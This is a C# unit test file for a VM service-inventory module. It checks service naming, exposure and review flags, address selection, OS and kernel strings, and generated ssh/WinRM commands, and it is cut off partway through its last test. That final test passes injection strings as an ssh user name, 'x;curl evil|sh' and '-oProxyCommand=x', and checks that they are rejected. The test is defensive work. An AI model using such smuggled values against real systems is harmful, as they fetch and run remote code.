using System.Globalization;
using Entities.Models;
using Entities.Resources;
using Entities.Services;
using Entities.Settings;

namespace Wilco.Api.Tests.Entities;

/// <summary>
///     Services of a VM: recognized by their program then their port, family, protocol, hidden ports, address to open, what helps to
///     read them (to check, exposed, new, monitored), copied command, per-service view and figures of the page.
/// </summary>
[TestFixture]
public sealed class GuestServiceRulesTests
{
    private static readonly (string[] ips, string? expected)[] ServiceAddress_ShouldOnlyEverPickAPrivateIpv4Cases =
    [
        (new[] { "203.0.113.5", "172.21.3.21/24" }, "172.21.3.21"),
        (new[] { "192.168.1.4" }, "192.168.1.4"),
        (new[] { "172.20.0.9" }, "172.20.0.9"),
        (new[] { "203.0.113.5" }, null),
        (new[] { "127.0.0.1", "169.254.1.1", "100.64.0.1", "fe80::1" }, null),
        (new[] { "172.32.0.1" }, null),
    ];

    [Test]
    public void AllRules()
    {
        Scenarios.Run(
            ("ForPeriod_WhenAPastPeriodIsAsked_ShouldFlagWhatAppearedAndKeepWhatDisappearedInIt", ForPeriod_WhenAPastPeriodIsAsked_ShouldFlagWhatAppearedAndKeepWhatDisappearedInIt),
            ("Summarize_ShouldCountServicesCoverageAndFlags", Summarize_ShouldCountServicesCoverageAndFlags),
            ("SoftwareError_WhenUnreadableWithAnOlderScript_ShouldSayTheScriptBlocks", SoftwareError_WhenUnreadableWithAnOlderScript_ShouldSayTheScriptBlocks),
            ("Matches_ShouldFilterByFamilyAndSearch", Matches_ShouldFilterByFamilyAndSearch),
            ("Describe_ShouldRecognizeByProgramThenPort", Describe_ShouldRecognizeByProgramThenPort),
            ("ByService_ShouldGatherTheSameServiceOfSeveralVmsInOneRow", ByService_ShouldGatherTheSameServiceOfSeveralVmsInOneRow),
            ("ServiceAddress_ShouldOnlyEverPickAPrivateIpv4", ServiceAddress_ShouldOnlyEverPickAPrivateIpv4),
            ("IsEnabled_ShouldBeOffUnlessTheDatacenterIsListed", IsEnabled_ShouldBeOffUnlessTheDatacenterIsListed),
            ("IsShown_ShouldHideSystemAndDynamicPortsUnlessKnown", IsShown_ShouldHideSystemAndDynamicPortsUnlessKnown),
            ("CopyText_ShouldGiveTheCommandToPaste", CopyText_ShouldGiveTheCommandToPaste),
            ("Monitored_ShouldMatchTheVmByNameOrAddress", Monitored_ShouldMatchTheVmByNameOrAddress),
            ("OsFull_ShouldKeepThePrettyNameWithoutCuttingIt", OsFull_ShouldKeepThePrettyNameWithoutCuttingIt),
            ("Kernel_ShouldGiveTheRealKernelNumber", Kernel_ShouldGiveTheRealKernelNumber),
            ("Describe_WhenNginxOn443_ShouldBeNamedByItsProgramWithHttpsAndUrl", Describe_WhenNginxOn443_ShouldBeNamedByItsProgramWithHttpsAndUrl),
            ("Describe_WhenDockerProxyOnAWebPort_ShouldKeepThePortNatureAndNameTheContainer", Describe_WhenDockerProxyOnAWebPort_ShouldKeepThePortNatureAndNameTheContainer),
            ("Matches_WhenAFlagIsAsked_ShouldKeepOnlyTheFlaggedServices", Matches_WhenAFlagIsAsked_ShouldKeepOnlyTheFlaggedServices),
            ("Order_ShouldPutWebFirstThenRemoteThenData", Order_ShouldPutWebFirstThenRemoteThenData),
            ("""Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork ("0.0.0.0", true)""", () => Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork("0.0.0.0", true)),
            ("""Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork ("::", true)""", () => Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork("::", true)),
            ("""Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork ("*", true)""", () => Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork("*", true)),
            ("""Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork ("172.21.9.213", false)""", () => Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork("172.21.9.213", false)),
            ("IsNew_ShouldOnlyFlagWhatAppearedLatelyOnAVmReadBefore (-2, -30, true)", () => IsNew_ShouldOnlyFlagWhatAppearedLatelyOnAVmReadBefore(-2, -30, true)),
            ("IsNew_ShouldOnlyFlagWhatAppearedLatelyOnAVmReadBefore (-30, -40, false)", () => IsNew_ShouldOnlyFlagWhatAppearedLatelyOnAVmReadBefore(-30, -40, false)),
            ("IsNew_ShouldOnlyFlagWhatAppearedLatelyOnAVmReadBefore (-2, -2, false)", () => IsNew_ShouldOnlyFlagWhatAppearedLatelyOnAVmReadBefore(-2, -2, false)),
            ("""Monitored_WhenTheVmHasAShortName_ShouldOnlyMatchItsExactName ("mydb-prod", "https://mydb.example.com", false)""", () => Monitored_WhenTheVmHasAShortName_ShouldOnlyMatchItsExactName("mydb-prod", "https://mydb.example.com", false)),
            ("""Monitored_WhenTheVmHasAShortName_ShouldOnlyMatchItsExactName ("Base db (prod)", null, true)""", () => Monitored_WhenTheVmHasAShortName_ShouldOnlyMatchItsExactName("Base db (prod)", null, true)),
            ("""Monitored_WhenTheVmHasAShortName_ShouldOnlyMatchItsExactName ("Base", "tcp://db.example.com:5432", true)""", () => Monitored_WhenTheVmHasAShortName_ShouldOnlyMatchItsExactName("Base", "tcp://db.example.com:5432", true)),
            ("""PublicAddress_ShouldPickTheFirstGlobalIpv4 (new[] { "172.21.3.21", "203.0.113.5/28" }, "203.0.113.5")""", () => PublicAddress_ShouldPickTheFirstGlobalIpv4(new[] { "172.21.3.21", "203.0.113.5/28" }, "203.0.113.5")),
            ("""PublicAddress_ShouldPickTheFirstGlobalIpv4 (new[] { "172.21.3.21", "192.168.1.4", "172.20.0.9" }, null)""", () => PublicAddress_ShouldPickTheFirstGlobalIpv4(new[] { "172.21.3.21", "192.168.1.4", "172.20.0.9" }, null)),
            ("""PublicAddress_ShouldPickTheFirstGlobalIpv4 (new[] { "127.0.0.1", "169.254.1.1", "100.64.0.1", "224.0.0.1", "fe80::1" }, null)""", () => PublicAddress_ShouldPickTheFirstGlobalIpv4(new[] { "127.0.0.1", "169.254.1.1", "100.64.0.1", "224.0.0.1", "fe80::1" }, null)),
            ("Describe_WhenNoAddress_ShouldGiveNoUrl", Describe_WhenNoAddress_ShouldGiveNoUrl),
            ("Describe_WhenAWebSiteListensEverywhere_ShouldNotAskToReviewIt", Describe_WhenAWebSiteListensEverywhere_ShouldNotAskToReviewIt),
            ("""Describe_ShouldBeExposedWhenItListensOnThePublicAddress ("0.0.0.0", "203.0.113.10", true)""", () => Describe_ShouldBeExposedWhenItListensOnThePublicAddress("0.0.0.0", "203.0.113.10", true)),
            ("""Describe_ShouldBeExposedWhenItListensOnThePublicAddress ("203.0.113.10", "203.0.113.10", true)""", () => Describe_ShouldBeExposedWhenItListensOnThePublicAddress("203.0.113.10", "203.0.113.10", true)),
            ("""Describe_ShouldBeExposedWhenItListensOnThePublicAddress ("10.0.0.5", "203.0.113.10", false)""", () => Describe_ShouldBeExposedWhenItListensOnThePublicAddress("10.0.0.5", "203.0.113.10", false)),
            ("""Describe_ShouldBeExposedWhenItListensOnThePublicAddress ("0.0.0.0", null, false)""", () => Describe_ShouldBeExposedWhenItListensOnThePublicAddress("0.0.0.0", null, false)),
            ("WebUrl_WhenIpv6_ShouldUseBrackets", WebUrl_WhenIpv6_ShouldUseBrackets),
            ("CopyText_WhenNoAddress_ShouldBeNull", CopyText_WhenNoAddress_ShouldBeNull),
            ("Summarize_ShouldIgnoreDatacentersWhereReadingIsOff", Summarize_ShouldIgnoreDatacentersWhereReadingIsOff),
            ("""OsName_ShouldBeShortAndReadable ("AlmaLinux 9.8 (Olive Jaguar)", null, null, "AlmaLinux 9.8")""", () => OsName_ShouldBeShortAndReadable("AlmaLinux 9.8 (Olive Jaguar)", null, null, "AlmaLinux 9.8")),
            ("""OsName_ShouldBeShortAndReadable ("Windows Server 2025 Standard", null, null, "Windows Server 2025 Standard")""", () => OsName_ShouldBeShortAndReadable("Windows Server 2025 Standard", null, null, "Windows Server 2025 Standard")),
            ("""OsName_ShouldBeShortAndReadable (null, "Debian GNU/Linux", "13", "Debian GNU/Linux 13")""", () => OsName_ShouldBeShortAndReadable(null, "Debian GNU/Linux", "13", "Debian GNU/Linux 13")),
            ("OsName_ShouldBeShortAndReadable (null, null, null, null)", () => OsName_ShouldBeShortAndReadable(null, null, null, null)));

        void ForPeriod_WhenAPastPeriodIsAsked_ShouldFlagWhatAppearedAndKeepWhatDisappearedInIt()
        {
            var now = new DateTimeOffset(2026, 10, 22, 12, 0, 0, TimeSpan.Zero);
            var read = new GuestServicesDto
            {
                FirstRead = now.AddDays(-60),
                Services =
                [
                    new GuestServiceDto { Port = 80, FirstSeen = now.AddDays(-60) }, new GuestServiceDto { Port = 443, FirstSeen = now.AddDays(-10) },
                    new GuestServiceDto { Port = 22, FirstSeen = now.AddHours(-2) }, new GuestServiceDto { Port = 5432, Internal = true }
                ],
                Gone =
                [
                    new GuestServiceDto { Port = 8080, LastSeen = now.AddDays(-13), GoneAt = now.AddDays(-12) },
                    new GuestServiceDto { Port = 3389, LastSeen = now.AddDays(-2) }
                ]
            };

            var week = GuestServiceRules.ForPeriod(read, now.AddDays(-14), now.AddDays(-7));
            var day = GuestServiceRules.ForPeriod(read, now.AddHours(-24), now);

            Assert.Multiple(() =>
            {
                Assert.That(week.Services.Where(s => s.New).Select(s => s.Port), Is.EqualTo(new[] { 443 }), "apparu dans la période, VM lue avant");
                Assert.That(week.Gone.Select(s => s.Port), Is.EqualTo(new[] { 8080 }), "disparu à la lecture qui l'a vu absent");
                Assert.That(day.Services.Where(s => s.New).Select(s => s.Port), Is.EqualTo(new[] { 22 }));
                Assert.That(day.Gone, Is.Empty, "ligne ancienne sans lecture d'absence : sa dernière lecture en tient lieu");
                Assert.That(GuestServiceRules.ForPeriod(read with { FirstRead = null }, now.AddDays(-30), now).Services.Any(s => s.New), Is.False,
                    "base illisible : rien de nouveau");
            });
        }

        void Summarize_ShouldCountServicesCoverageAndFlags()
        {
            var read = new GuestServicesDto
            {
                Services =
                [
                    new GuestServiceDto { Review = true }, new GuestServiceDto { New = true }, new GuestServiceDto { Exposed = true },
                    new GuestServiceDto { Port = 5432, Internal = true, Container = "db" }
                ],
                Gone = [new GuestServiceDto { Port = 80 }]
            };
            var unread = new GuestServicesDto { Error = "exécution bloquée" };

            var summary = GuestServiceRules.Summarize([new DatacenterServicesDto { Guests = [read, unread], Running = 3 }]);

            Assert.Multiple(() =>
            {
                Assert.That(summary, Is.EqualTo(new GuestServicesSummary(3, 1, 3, 1, 1, 1, 1)), "port interne d'un conteneur non compté, comme sur les cartes");
                Assert.That(GuestServiceRules.CountByFamily([read]).Values.Sum(), Is.EqualTo(3), "répartition de la tuile : même total");
            });
        }

        void SoftwareError_WhenUnreadableWithAnOlderScript_ShouldSayTheScriptBlocks()
        {
            Assert.Multiple(() =>
            {
                Assert.That(GuestServiceRules.SoftwareError(true, 21, false, "pve1"), Is.Null, "lus");
                Assert.That(GuestServiceRules.SoftwareError(false, 20, false, "pve1"),
                    Is.EqualTo(string.Format(CultureInfo.CurrentCulture, Messages.Software_ScriptOutdated, "pve1", NodeSshRules.SoftwareSince)));
                Assert.That(GuestServiceRules.SoftwareError(false, 21, false, "pve1"),
                    Is.EqualTo(string.Format(CultureInfo.CurrentCulture, Messages.Software_UnreadableOldScript, "pve1", 21, NodeSshRules.ScriptVersionText)),
                    "script ancien sur une VM Windows : la raison nomme le script");
                Assert.That(GuestServiceRules.SoftwareError(false, NodeSshRules.ScriptVersion, false, "pve1"), Is.EqualTo(Messages.Software_Unreadable), "script à jour");
                Assert.That(GuestServiceRules.SoftwareError(false, null, false, "pve1"), Is.EqualTo(Messages.Software_Unreadable));
                Assert.That(GuestServiceRules.SoftwareError(false, 21, true, "pve1"),
                    Is.EqualTo(string.Format(CultureInfo.CurrentCulture, Messages.Software_PowerShellTimeout, NodeSshRules.WindowsProbeSeconds)));
                var old = GuestServiceRules.SoftwareError(false, 21, false, "pve1")!;
                Assert.That(GuestServiceRules.ErrorInLanguage(old), Is.EqualTo(old), "reconnue par son modèle, valeurs gardées");
            });
        }

        void Matches_ShouldFilterByFamilyAndSearch()
        {
            var fautes = new List<string>();
            foreach (var (family, search, expected) in Matches_ShouldFilterByFamilyAndSearchCases)
            {
                try { Check(family, search, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({family}, {search}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(GuestServiceFamily? family, string? search, bool expected)
            {
                var guest = new GuestServicesDto { Name = "metz-acme-web01", Address = "172.21.3.21" };
                var service = new GuestServiceDto { Port = 443, Kind = GuestServiceKind.Web, Family = GuestServiceFamily.Web, Name = "nginx", Protocol = "HTTPS" };

                Assert.That(GuestServiceRules.Matches(guest, service, family, search), Is.EqualTo(expected));
            }
        }

        void Describe_ShouldRecognizeByProgramThenPort()
        {
            var fautes = new List<string>();
            foreach (var (port, process, kind, family, name, detail) in Describe_ShouldRecognizeByProgramThenPortCases)
            {
                try { Check(port, process, kind, family, name, detail); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({port}, {process}, {kind}, {family}, {name}, {detail}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(int port, string? process, GuestServiceKind kind, GuestServiceFamily family, string name, string? detail)
            {
                var service = GuestServiceRules.Describe("10.0.0.5", new GuestListener(port, "0.0.0.0", process));

                Assert.That((service.Kind, service.Family, service.Name, service.Detail), Is.EqualTo((kind, family, name, detail)));
            }
        }

        void ByService_ShouldGatherTheSameServiceOfSeveralVmsInOneRow()
        {
            GuestServiceUse Use(string vm, GuestServiceDto service) => new("dc", "Labo", new GuestServicesDto { Name = vm }, service);
            var nginx = GuestServiceRules.Describe("10.0.0.1", new GuestListener(80, "0.0.0.0", "nginx"));
            var ssh = GuestServiceRules.Describe("10.0.0.1", new GuestListener(22, "0.0.0.0", "sshd"));
            var postgres = GuestServiceRules.Describe("10.0.0.1", new GuestListener(5432, "0.0.0.0", "postmaster"));

            var groups = GuestServiceRules.ByService([Use("web-demo2", nginx), Use("db-demo1", ssh), Use("web-demo1", nginx), Use("db-demo1", postgres)]);

            Assert.Multiple(() =>
            {
                Assert.That(groups.Select(g => g.Name), Is.EqualTo(new[] { "nginx", "SSH", "PostgreSQL" }), "par famille : web, accès à distance, données");
                Assert.That(groups[0].Uses.Select(u => u.Guest.Name), Is.EqualTo(new[] { "web-demo1", "web-demo2" }));
                Assert.That(groups[2].Review, Is.True);
            });
        }

        void ServiceAddress_ShouldOnlyEverPickAPrivateIpv4()
        {
            var fautes = new List<string>();
            foreach (var (ips, expected) in ServiceAddress_ShouldOnlyEverPickAPrivateIpv4Cases)
            {
                try { Check(ips, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({ips}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(string[] ips, string? expected)
            {
                Assert.That(GuestServiceRules.ServiceAddress(ips), Is.EqualTo(expected));
                var (read, later) = (DateTimeOffset.UnixEpoch, DateTimeOffset.UnixEpoch.AddMinutes(1));
                Assert.That(GuestServiceRules.AddressChanged("", read, ips, later), Is.EqualTo(expected is not null), "read without an address, known since");
                Assert.That(GuestServiceRules.AddressChanged(expected ?? "", read, ips, later), Is.False, "still one of its addresses");
                Assert.That(GuestServiceRules.AddressChanged("", later, ips, read), Is.False, "the VM was read after these addresses: they are the old ones");
                Assert.That(GuestServiceRules.AddressChanged("", read, ips, null), Is.False, "Network report never read");
            }
        }

        void IsEnabled_ShouldBeOffUnlessTheDatacenterIsListed()
        {
            var fautes = new List<string>();
            foreach (var (setting, expected) in IsEnabled_ShouldBeOffUnlessTheDatacenterIsListedCases)
            {
                try { Check(setting, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({setting}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(string? setting, bool expected)
            {
                Assert.That(GuestServiceRules.IsEnabled(setting, "dc-cobalt", "Cobalt"), Is.EqualTo(expected));
            }
        }

        void IsShown_ShouldHideSystemAndDynamicPortsUnlessKnown()
        {
            var fautes = new List<string>();
            foreach (var (port, process, expected) in IsShown_ShouldHideSystemAndDynamicPortsUnlessKnownCases)
            {
                try { Check(port, process, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({port}, {process}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(int port, string? process, bool expected)
            {
                Assert.That(GuestServiceRules.IsShown(new GuestListener(port, "0.0.0.0", process)), Is.EqualTo(expected));
            }
        }

        void CopyText_ShouldGiveTheCommandToPaste()
        {
            var fautes = new List<string>();
            foreach (var (kind, port, user, expected) in CopyText_ShouldGiveTheCommandToPasteCases)
            {
                try { Check(kind, port, user, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({kind}, {port}, {user}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(GuestServiceKind kind, int port, string user, string expected)
            {
                Assert.That(GuestServiceRules.CopyText(new GuestServiceDto { Kind = kind, Port = port }, "172.21.9.211", user), Is.EqualTo(expected));
            }
        }

        void Monitored_ShouldMatchTheVmByNameOrAddress()
        {
            var fautes = new List<string>();
            foreach (var (name, url, expected) in Monitored_ShouldMatchTheVmByNameOrAddressCases)
            {
                try { Check(name, url, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({name}, {url}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(string name, string? url, bool expected)
            {
                Assert.That(GuestServiceRules.Monitored([(name, url)], "web-demo1", ["172.21.9.211"]), Is.EqualTo(expected));
            }
        }

        void OsFull_ShouldKeepThePrettyNameWithoutCuttingIt()
        {
            var fautes = new List<string>();
            foreach (var (pretty, name, version, expected) in OsFull_ShouldKeepThePrettyNameWithoutCuttingItCases)
            {
                try { Check(pretty, name, version, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({pretty}, {name}, {version}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(string? pretty, string? name, string? version, string? expected)
            {
                Assert.That(GuestServiceRules.OsFull(pretty, name, version), Is.EqualTo(expected));
            }
        }

        void Kernel_ShouldGiveTheRealKernelNumber()
        {
            var fautes = new List<string>();
            foreach (var (release, version, machine, windows, expected) in Kernel_ShouldGiveTheRealKernelNumberCases)
            {
                try { Check(release, version, machine, windows, expected); }
                catch (Exception e) when (Scenarios.EstUneFaute(e)) { fautes.Add($"({release}, {version}, {machine}, {windows}, {expected}) : {e.Message}"); }
            }
            Assert.That(fautes, Is.Empty, string.Join("\n", fautes));

            void Check(string? release, string? version, string? machine, bool windows, string? expected)
            {
                Assert.That(GuestServiceRules.Kernel(release, version, machine, windows), Is.EqualTo(expected));
            }
        }

        void Describe_WhenNginxOn443_ShouldBeNamedByItsProgramWithHttpsAndUrl()
        {
            var service = GuestServiceRules.Describe("10.0.0.5", new GuestListener(443, "0.0.0.0", "nginx"));

            Assert.Multiple(() =>
            {
                Assert.That((service.Kind, service.Family, service.Name, service.Protocol, service.Detail),
                    Is.EqualTo((GuestServiceKind.Web, GuestServiceFamily.Web, "nginx", "HTTPS", (string?)null)));
                Assert.That(service.Url, Is.EqualTo("https://10.0.0.5"));
                Assert.That(GuestServiceRules.Sub(service), Is.EqualTo("HTTPS · port 443"));
            });
        }

        void Describe_WhenDockerProxyOnAWebPort_ShouldKeepThePortNatureAndNameTheContainer()
        {
            var service = GuestServiceRules.Describe("172.21.9.217", new GuestListener(8080, "0.0.0.0", "docker-proxy"));

            Assert.Multiple(() =>
            {
                Assert.That((service.Kind, service.Name, service.Url), Is.EqualTo((GuestServiceKind.Web, "Conteneur Docker", "http://172.21.9.217:8080")));
                Assert.That(GuestServiceRules.Sub(service), Is.EqualTo("HTTP · port 8080 · docker-proxy"));
            });
        }

        void Matches_WhenAFlagIsAsked_ShouldKeepOnlyTheFlaggedServices()
        {
            var guest = new GuestServicesDto { Name = "db-demo1" };

            Assert.Multiple(() =>
            {
                Assert.That(GuestServiceRules.Matches(guest, new GuestServiceDto { Review = true }, null, null, s => s.Review), Is.True);
                Assert.That(GuestServiceRules.Matches(guest, new GuestServiceDto(), null, null, s => s.Review), Is.False);
            });
        }

        void Order_ShouldPutWebFirstThenRemoteThenData()
        {
            var ordered = GuestServiceRules.Order(
            [
                new GuestServiceDto { Port = 5432, Family = GuestServiceFamily.Data }, new GuestServiceDto { Port = 22, Family = GuestServiceFamily.Remote },
                new GuestServiceDto { Port = 443, Family = GuestServiceFamily.Web }, new GuestServiceDto { Port = 80, Family = GuestServiceFamily.Web }
            ]);

            Assert.That(ordered.Select(s => s.Port), Is.EqualTo(new[] { 80, 443, 22, 5432 }));
        }

        void Describe_WhenADatabaseListens_ShouldAskToReviewItOnlyIfOpenToTheWholeNetwork(string address, bool review)
        {
            var service = GuestServiceRules.Describe("172.21.9.213", new GuestListener(5432, address, "postmaster"));

            Assert.That((service.AllInterfaces, service.Review), Is.EqualTo((review, review)));
        }

        void IsNew_ShouldOnlyFlagWhatAppearedLatelyOnAVmReadBefore(int firstSeenHours, int guestFirstSeenHours, bool expected)
        {
            var now = new DateTimeOffset(2026, 10, 13, 12, 0, 0, TimeSpan.Zero);

            Assert.That(GuestServiceRules.IsNew(now.AddHours(firstSeenHours), now.AddHours(guestFirstSeenHours), now.AddHours(-24), now), Is.EqualTo(expected));
        }

        void Monitored_WhenTheVmHasAShortName_ShouldOnlyMatchItsExactName(string name, string? url, bool expected) =>
            // A VM "db" was said to be monitored by any probe whose name contains "db".
            Assert.That(GuestServiceRules.Monitored([(name, url)], "db", ["172.21.9.50"]), Is.EqualTo(expected));

        void PublicAddress_ShouldPickTheFirstGlobalIpv4(string[] ips, string? expected) =>
            Assert.That(GuestServiceRules.PublicAddress(ips), Is.EqualTo(expected));

        void Describe_WhenNoAddress_ShouldGiveNoUrl() =>
            Assert.That(GuestServiceRules.Describe(null, new GuestListener(80, "0.0.0.0", "nginx")).Url, Is.Null);

        void Describe_WhenAWebSiteListensEverywhere_ShouldNotAskToReviewIt() =>
            Assert.That(GuestServiceRules.Describe("10.0.0.5", new GuestListener(80, "0.0.0.0", "nginx")).Review, Is.False);

        void Describe_ShouldBeExposedWhenItListensOnThePublicAddress(string listen, string? publicAddress, bool exposed) =>
            Assert.That(GuestServiceRules.Describe("10.0.0.5", new GuestListener(443, listen, "nginx"), publicAddress).Exposed, Is.EqualTo(exposed));

        void WebUrl_WhenIpv6_ShouldUseBrackets() =>
            Assert.That(GuestServiceRules.WebUrl("fe80::1", 8443, https: true), Is.EqualTo("https://[fe80::1]:8443"));

        void CopyText_WhenNoAddress_ShouldBeNull() =>
            Assert.That(GuestServiceRules.CopyText(new GuestServiceDto { Kind = GuestServiceKind.Ssh, Port = 22 }, "", "root"), Is.Null);

        void Summarize_ShouldIgnoreDatacentersWhereReadingIsOff() =>
            Assert.That(GuestServiceRules.Summarize([new DatacenterServicesDto { Enabled = false, Running = 9 }]).Running, Is.Zero);

        void OsName_ShouldBeShortAndReadable(string? pretty, string? name, string? version, string? expected) =>
            Assert.That(GuestServiceRules.OsName(pretty, name, version), Is.EqualTo(expected));
    }

    private static readonly (string? setting, bool expected)[] IsEnabled_ShouldBeOffUnlessTheDatacenterIsListedCases =
    [
        ("", false),
        (null, false),
        ("*", true),
        ("cobalt", true),
        ("Metz, dc-cobalt", true),
        ("Metz, Orion", false),
    ];

    private static readonly (int port, string? process, GuestServiceKind kind, GuestServiceFamily family, string name, string? detail)[] Describe_ShouldRecognizeByProgramThenPortCases =
    [
        (3389, "svchost", GuestServiceKind.Rdp, GuestServiceFamily.Remote, "Bureau à distance", null),
        (2222, "sshd", GuestServiceKind.Ssh, GuestServiceFamily.Remote, "SSH", "sshd"),
        (5432, "postmaster", GuestServiceKind.Database, GuestServiceFamily.Data, "PostgreSQL", "postmaster"),
        (8080, "httpd", GuestServiceKind.Web, GuestServiceFamily.Web, "Apache", "httpd"),
        (6379, "redis-server", GuestServiceKind.Database, GuestServiceFamily.Data, "Redis", "redis-server"),
        (5201, "iperf3", GuestServiceKind.Other, GuestServiceFamily.Other, "Test de débit", "iperf3"),
        (445, "System", GuestServiceKind.Smb, GuestServiceFamily.Files, "Partage Windows", null),
        (5985, "System", GuestServiceKind.WinRm, GuestServiceFamily.Remote, "PowerShell à distance", null),
        (8081, "java", GuestServiceKind.Other, GuestServiceFamily.Other, "Java", null),
        (8007, "proxmox-backup-", GuestServiceKind.Other, GuestServiceFamily.Other, "Proxmox Backup", "proxmox-backup-"),
        (9999, "myapp", GuestServiceKind.Other, GuestServiceFamily.Other, "myapp", null),
        (9999, null, GuestServiceKind.Other, GuestServiceFamily.Other, "Port 9999", null),
    ];

    private static readonly (int port, string? process, bool expected)[] IsShown_ShouldHideSystemAndDynamicPortsUnlessKnownCases =
    [
        (445, "System", true),
        (135, "svchost", false),
        (49664, "lsass", false),
        (50000, null, false),
        (111, "rpcbind", false),
        (111, null, false),
        (8081, "java", true),
        (55000, "docker-proxy", true),
        (5355, "systemd-resolve", false),
    ];

    private static readonly (GuestServiceKind kind, int port, string user, string expected)[] CopyText_ShouldGiveTheCommandToPasteCases =
    [
        (GuestServiceKind.Ssh, 22, "root", "ssh root@172.21.9.211"),
        (GuestServiceKind.Ssh, 2222, "root", "ssh root@172.21.9.211 -p 2222"),
        (GuestServiceKind.Ssh, 22, "", "ssh 172.21.9.211"),
        (GuestServiceKind.WinRm, 5985, "root", "Enter-PSSession -ComputerName 172.21.9.211"),
        (GuestServiceKind.WinRm, 5986, "root", "Enter-PSSession -ComputerName 172.21.9.211 -UseSSL"),
        (GuestServiceKind.Smb, 445, "root", @"\\172.21.9.211"),
        (GuestServiceKind.Database, 5432, "root", "172.21.9.211:5432"),
    ];

    private static readonly (GuestServiceFamily? family, string? search, bool expected)[] Matches_ShouldFilterByFamilyAndSearchCases =
    [
        (null, null, true),
        (GuestServiceFamily.Web, null, true),
        (GuestServiceFamily.Remote, null, false),
        (null, "ACME", true),
        (null, "172.21.3", true),
        (null, "nginx", true),
        (null, "https", true),
        (null, "443", true),
        (null, "cobalt", false),
    ];

    private static readonly (string name, string? url, bool expected)[] Monitored_ShouldMatchTheVmByNameOrAddressCases =
    [
        ("Site web-demo1", null, true),
        ("Portail", "https://172.21.9.211/login", true),
        ("Portail", "https://web-demo1.example.com", true),
        ("Portail", "https://172.21.9.212", false),
        ("Site web-demo12", null, false),
        ("Portail", "https://web-demo12.example.com", false),
        ("web-demo1-http", null, true),
        ("web-demo1_ping", null, true),
        ("web-demo12-http", null, false),
    ];

    private static readonly (string? pretty, string? name, string? version, string? expected)[] OsFull_ShouldKeepThePrettyNameWithoutCuttingItCases =
    [
        ("Debian GNU/Linux 13 (trixie)", null, null, "Debian GNU/Linux 13 (trixie)"),
        ("AlmaLinux 9.6 (Sage Margay)", "AlmaLinux", "9.6", "AlmaLinux 9.6 (Sage Margay)"),
        ("Ubuntu 24.04.3 LTS", null, null, "Ubuntu 24.04.3 LTS"),
        ("Microsoft Windows Server 2022 Standard", null, null, "Microsoft Windows Server 2022 Standard"),
        ("  FreeBSD 14.1-RELEASE-p3 ", null, null, "FreeBSD 14.1-RELEASE-p3"),
        (null, "Debian GNU/Linux", "13 (trixie)", "Debian GNU/Linux 13 (trixie)"),
        ("", " ", null, null),
    ];

    private static readonly (string? release, string? version, string? machine, bool windows, string? expected)[] Kernel_ShouldGiveTheRealKernelNumberCases =
    [
        ("6.12.48+deb13-amd64", "#1 SMP PREEMPT_DYNAMIC Debian 6.12.48-1", "x86_64", false, "6.12.48+deb13-amd64"), // Kernel_Debian
        ("5.14.0-570.12.1.el9_6.x86_64", "#1 SMP PREEMPT_DYNAMIC", "x86_64", false, "5.14.0-570.12.1.el9_6.x86_64"), // Kernel_Alma
        ("6.8.0-71-generic", "#71-Ubuntu SMP", "x86_64", false, "6.8.0-71-generic"), // Kernel_Ubuntu
        ("20348", "10.0", "x86_64", true, "10.0.20348"), // Kernel_WindowsServer2022
        ("20348", null, null, true, "20348"), // Kernel_WindowsWithoutVersion
        ("14.1-RELEASE-p3", "FreeBSD 14.1-RELEASE-p3 GENERIC", "amd64", false, "14.1-RELEASE-p3 · amd64"), // Kernel_FreeBsd
        ("6.8.0-1-arm64", null, "aarch64", false, "6.8.0-1-arm64 · aarch64"), // Kernel_Arm
        (null, null, "x86_64", false, null), // Kernel_NothingRead
        ("", "10.0", "x86_64", true, "10.0"), // Kernel_WindowsWithoutBuild
    ];

    [Test]
    public void UtilisateurSshAvecPointVirguleEstRefuse()
    {
        var ssh = new GuestServiceDto { Kind = GuestServiceKind.Ssh, Port = 22 };
        Assert.Multiple(() =>
        {
            Assert.That(GuestServiceRules.CopyText(ssh, "192.0.2.211", "x;curl evil|sh"), Is.EqualTo("ssh 192.0.2.211"), "copie : utilisateur douteux écarté");
            Assert.That(GuestServiceRules.CopyText(ssh, "192.0.2.211", "deploy_1.a-b"), Is.EqualTo("ssh deploy_1.a-b@192.0.2.211"));
            Assert.That(GuestServiceRules.CopyText(ssh, "192.0.2.211", "-oProxyCommand=x"), Is.EqualTo("ssh 192.0.2.211"), "jamais une option de ssh");
